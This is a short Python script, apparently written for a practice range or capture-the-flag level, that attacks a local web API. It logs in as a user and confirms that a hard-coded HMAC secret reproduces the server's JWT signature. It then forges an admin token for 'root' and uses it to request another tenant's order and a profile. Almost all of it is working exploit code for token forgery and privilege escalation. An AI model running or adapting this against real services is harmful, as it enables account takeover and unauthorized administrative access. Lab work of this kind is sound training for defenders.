import json,urllib.request,urllib.error,hmac,hashlib,base64,time
BASE="http://127.0.0.1:8890"
def http(m,p,body=None,tok=None):
    d=json.dumps(body).encode() if body is not None else None
    h={"Content-Type":"application/json"} if body is not None else {}
    if tok: h["Authorization"]="Bearer "+tok
    r=urllib.request.Request(BASE+p,data=d,headers=h,method=m)
    try:
        with urllib.request.urlopen(r,timeout=8) as x: return x.status,x.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
b64u=lambda b: base64.urlsafe_b64encode(b).decode().rstrip("=")
s,raw=http("POST","/api/login",{"username":"alice","password":"alice123"})
print("login",s,raw[:300])
tok=json.loads(raw).get("token")
if tok:
    h,p,sig=tok.split(".")
    exp=b64u(hmac.new(b"range-demo-secret-do-not-reuse",f"{h}.{p}".encode(),hashlib.sha256).digest())
    print("sig srv  ",sig)
    print("sig local",exp)
    print("MATCH",hmac.compare_digest(exp,sig))
    # forge root with exp for level3
    hdr=b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    pl=b64u(json.dumps({"sub":"root","role":"admin","tenant":"t0","exp":int(time.time())+3600},separators=(",",":")).encode())
    sg=b64u(hmac.new(b"range-demo-secret-do-not-reuse",f"{hdr}.{pl}".encode(),hashlib.sha256).digest())
    ftok=f"{hdr}.{pl}.{sg}"
    for path in ["/api/orders/3","/api/user/profile"]:
        print(path, http("GET",path,tok=ftok))
